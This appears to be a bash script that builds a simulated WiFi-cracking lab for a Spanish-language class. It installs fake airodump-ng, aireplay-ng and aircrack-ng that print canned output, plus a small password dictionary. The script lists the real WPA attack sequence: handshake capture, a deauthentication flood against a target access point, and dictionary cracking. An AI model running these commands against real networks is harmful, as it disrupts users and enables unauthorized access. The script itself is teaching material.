#!/bin/bash

mkdir -p /lab/wifi/bin /lab/wifi/capturas /lab/wifi/diccionarios /lab/wifi/resultados

cat > /lab/wifi/diccionarios/diccionario_wifi.txt <<'DICT'
password
12345678
qwerty123
wifilab2026
starwars1
universidad
seguridad
DICT

cat > /lab/wifi/bin/airodump-ng <<'AIRODUMP'
#!/bin/bash

ARGS="$*"

if [ "$ARGS" = "wlan1mon" ]; then
cat <<'OUT'

 CH  6 ][ Elapsed: 25 s ][ 2026-06-01

 BSSID              PWR  Beacons    #Data, #/s  CH   MB   ENC  CIPHER AUTH ESSID

 F0:9F:C2:AA:19:29  -29      142       87    2   1   54e  WEP  WEP         wifi-wep
 F0:9F:C2:71:22:12  -41      118       12    0   6   54e  WPA2 CCMP   PSK  wifi-psk

 BSSID              STATION            PWR   Rate    Lost    Frames  Notes

 F0:9F:C2:AA:19:29  02:00:00:00:01:00  -35   54e-54e    0        52
 F0:9F:C2:71:22:12  02:AA:BB:CC:DD:EE  -43   54e-54e    0        31

OUT
exit 0
fi

if [ "$ARGS" = "--bssid F0:9F:C2:71:22:12 -c 6 -w /lab/wifi/capturas/wifi_wpa wlan1mon" ]; then
touch /lab/wifi/capturas/wifi_wpa.cap
cat <<'OUT'

 CH  6 ][ Elapsed: 36 s ][ 2026-06-01 ][ WPA handshake: F0:9F:C2:71:22:12

 BSSID              PWR RXQ  Beacons    #Data, #/s  CH   MB   ENC  CIPHER AUTH ESSID

 F0:9F:C2:71:22:12  -40 100      287       42    1   6   54e  WPA2 CCMP   PSK  wifi-psk

 BSSID              STATION            PWR   Rate    Lost    Frames  Notes

 F0:9F:C2:71:22:12  02:AA:BB:CC:DD:EE  -39   54e-54e    0       116  EAPOL

OUT
exit 0
fi

echo "airodump-ng laboratorio WiFi migrado"
echo "Comandos validos:"
echo "  airodump-ng wlan1mon"
echo "  airodump-ng --bssid F0:9F:C2:71:22:12 -c 6 -w /lab/wifi/capturas/wifi_wpa wlan1mon"
exit 1
AIRODUMP

cat > /lab/wifi/bin/aireplay-ng <<'AIREPLAY'
#!/bin/bash

ARGS="$*"

if [ "$ARGS" = "--deauth 15 -a F0:9F:C2:71:22:12 wlan1mon" ]; then
cat <<'OUT'
09:28:14  Waiting for beacon frame (BSSID: F0:9F:C2:71:22:12) on channel 6
09:28:14  Sending 64 directed DeAuth (code 7). STMAC: [02:AA:BB:CC:DD:EE] [ 0|64 ACKs]
09:28:15  Sending 64 directed DeAuth (code 7). STMAC: [02:AA:BB:CC:DD:EE] [ 0|64 ACKs]
09:28:16  Sending 64 directed DeAuth (code 7). STMAC: [02:AA:BB:CC:DD:EE] [ 0|64 ACKs]
09:28:17  Sending 64 directed DeAuth (code 7). STMAC: [02:AA:BB:CC:DD:EE] [ 0|64 ACKs]
09:28:18  Sending 64 directed DeAuth (code 7). STMAC: [02:AA:BB:CC:DD:EE] [ 0|64 ACKs]

Ataque de deautenticacion lanzado.
Vuelve a consultar airodump-ng para comprobar si aparece WPA handshake.
OUT
exit 0
fi

echo "aireplay-ng laboratorio WiFi migrado"
echo "Este comando no coincide con el esperado para la segunda parte WPA."
echo
echo "Comando valido:"
echo "  aireplay-ng --deauth 15 -a F0:9F:C2:71:22:12 wlan1mon"
exit 1
AIREPLAY

cat > /lab/wifi/bin/aircrack-ng <<'AIRCRACK'
#!/bin/bash

ARGS="$*"

if [ "$ARGS" = "-w /lab/wifi/diccionarios/diccionario_wifi.txt /lab/wifi/capturas/wifi_wpa.cap" ]; then
cat <<'OUT'
Opening /lab/wifi/capturas/wifi_wpa.cap
Reading packets, please wait...

                                 Aircrack-ng 1.7

      [00:00:01] 6/6 keys tested (542.18 k/s)

      Time left: 0 seconds                                      100.00%

                           KEY FOUND! [ wifilab2026 ]

      Master Key     : 11 22 33 44 55 66 77 88 99 AA BB CC DD EE FF 00
                       12 34 56 78 90 AB CD EF 11 22 33 44 55 66 77 88

      Transient Key  : AA BB CC DD EE FF 00 11 22 33 44 55 66 77 88 99
                       00 11 22 33 44 55 66 77 88 99 AA BB CC DD EE FF

      EAPOL HMAC     : 4A 6F 8D 9C 2B 1E 77 20 10 AA 8C 92 45 73 19 01

OUT
exit 0
fi

if [ "$ARGS" = "/lab/wifi/capturas/wifi_wpa.cap -w /lab/wifi/diccionarios/diccionario_wifi.txt" ]; then
cat <<'OUT'
Opening /lab/wifi/capturas/wifi_wpa.cap
Reading packets, please wait...

                                 Aircrack-ng 1.7

      [00:00:01] 6/6 keys tested (542.18 k/s)

                           KEY FOUND! [ wifilab2026 ]

      Master Key     : 11 22 33 44 55 66 77 88 99 AA BB CC DD EE FF 00
      Transient Key  : AA BB CC DD EE FF 00 11 22 33 44 55 66 77 88 99

OUT
exit 0
fi

echo "aircrack-ng laboratorio WiFi migrado"
echo "Comando valido:"
echo "  aircrack-ng -w /lab/wifi/diccionarios/diccionario_wifi.txt /lab/wifi/capturas/wifi_wpa.cap"
exit 1
AIRCRACK

chmod +x /lab/wifi/bin/airodump-ng /lab/wifi/bin/aireplay-ng /lab/wifi/bin/aircrack-ng

cat > /lab/wifi/activar-lab-wifi.sh <<'ACTIVAR'
#!/bin/bash
export PATH="/lab/wifi/bin:$PATH"
echo "Laboratorio WiFi activado."
echo "Ahora puedes usar: airmon-ng, airodump-ng, aireplay-ng y aircrack-ng."
ACTIVAR

chmod +x /lab/wifi/activar-lab-wifi.sh

echo "=================================================="
echo " Segunda parte WPA preparada"
echo "=================================================="
echo
echo "Ejecuta ahora:"
echo "source /lab/wifi/activar-lab-wifi.sh"
echo
echo "Comandos de la segunda parte:"
echo "airodump-ng wlan1mon"
echo "airodump-ng --bssid F0:9F:C2:71:22:12 -c 6 -w /lab/wifi/capturas/wifi_wpa wlan1mon"
echo "aireplay-ng --deauth 15 -a F0:9F:C2:71:22:12 wlan1mon"
echo "aircrack-ng -w /lab/wifi/diccionarios/diccionario_wifi.txt /lab/wifi/capturas/wifi_wpa.cap"

